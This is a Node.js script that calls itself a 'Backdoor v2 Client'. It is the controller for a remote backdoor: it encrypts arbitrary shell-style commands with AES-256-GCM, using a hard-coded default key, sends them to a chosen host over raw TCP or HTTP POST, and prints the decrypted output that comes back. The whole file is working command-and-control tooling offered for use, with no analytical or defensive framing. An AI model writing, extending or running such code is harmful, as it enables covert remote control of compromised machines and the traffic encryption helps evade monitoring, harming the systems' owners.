#!/usr/bin/env node
'use strict';

/*
 * Backdoor v2 Client — Encrypted command sender
 * Usage: node client.js [--http|--tcp] <host> <port> [command]
 * Default mode: tcp
 */

const crypto = require('crypto');
const net = require('net');
const http = require('http');

const env = process.env || {};
const SECRET = env['NODE_BK_KEY'] || 'BK_DEFAULT_KEY_v2_2024';
const SALT = Buffer.from('bkdsaltv2', 'utf8');
const KEY = crypto.pbkdf2Sync(SECRET, SALT, 100000, 32, 'sha512');

function encrypt(plain) {
  const iv = crypto.randomBytes(12);
  const c = crypto.createCipheriv('aes-256-gcm', KEY, iv);
  const ct = Buffer.concat([c.update(plain, 'utf8'), c.final()]);
  return Buffer.concat([iv, c.getAuthTag(), ct]).toString('base64');
}

function decrypt(b64) {
  const buf = Buffer.from(b64, 'base64');
  const iv = buf.subarray(0, 12);
  const tag = buf.subarray(12, 28);
  const ct = buf.subarray(28);
  const d = crypto.createDecipheriv('aes-256-gcm', KEY, iv);
  d.setAuthTag(tag);
  return Buffer.concat([d.update(ct), d.final()]).toString('utf8');
}

var mode = 'tcp';
var args = process.argv.slice(2);

if (args[0] === '--http') { mode = 'http'; args.shift(); }
else if (args[0] === '--tcp') { mode = 'tcp'; args.shift(); }

if (args.length < 2) {
  console.error('Usage: node client.js [--http|--tcp] <host> <port> [command]');
  console.error('  --http  send via HTTP POST');
  console.error('  --tcp   send via raw TCP (default)');
  console.error('Env: NODE_BK_KEY=key  (must match server)');
  process.exit(1);
}

var host = args[0];
var port = parseInt(args[1], 10);
var cmd = args.slice(2).join(' ');

if (!cmd) {
  var chunks = [];
  process.stdin.on('data', function(c) { chunks.push(c); });
  process.stdin.on('end', function() {
    cmd = Buffer.concat(chunks).toString().trim();
    if (!cmd) { console.error('No command'); process.exit(1); }
    doSend(cmd);
  });
} else {
  doSend(cmd);
}

function doSend(cmd) {
  if (mode === 'http') sendHTTP(host, port, cmd);
  else sendTCP(host, port, cmd);
}

function sendTCP(host, port, cmd) {
  var done = false;
  var timer = setTimeout(function() {
    if (done) return;
    done = true;
    console.error('Timeout');
    process.exit(1);
  }, 30000);
  var sock = net.connect(port, host, function() {
    sock.write(encrypt(cmd) + '\n');
  });
  var buf = Buffer.alloc(0);
  sock.on('data', function(c) {
    buf = Buffer.concat([buf, c]);
    var nl = buf.indexOf(0x0a);
    if (nl >= 0) {
      if (done) return;
      done = true;
      clearTimeout(timer);
      var pl = buf.subarray(0, nl).toString();
      try { process.stdout.write(decrypt(pl)); }
      catch(e) { console.error('Decrypt error:', e.message); }
      sock.end();
      process.exit(0);
    }
  });
  sock.on('error', function(e) {
    if (done) return;
    done = true;
    clearTimeout(timer);
    console.error('TCP error:', e.message);
    process.exit(1);
  });
}

function sendHTTP(host, port, cmd) {
  var done = false;
  var timer = setTimeout(function() {
    if (done) return;
    done = true;
    console.error('Timeout');
    process.exit(1);
  }, 30000);
  var payload = encrypt(cmd);
  var req = http.request({
    hostname: host,
    port: port,
    path: '/',
    method: 'POST',
    headers: {
      'Content-Type': 'text/plain',
      'Content-Length': Buffer.byteLength(payload),
    },
  }, function(res) {
    var body = [];
    res.on('data', function(c) { body.push(c); });
    res.on('end', function() {
      if (done) return;
      done = true;
      clearTimeout(timer);
      try { process.stdout.write(decrypt(Buffer.concat(body).toString())); }
      catch(e) { console.error('Decrypt error:', e.message); }
      process.exit(0);
    });
  });
  req.on('error', function(e) {
    if (done) return;
    done = true;
    clearTimeout(timer);
    console.error('HTTP error:', e.message);
    process.exit(1);
  });
  req.write(payload);
  req.end();
}
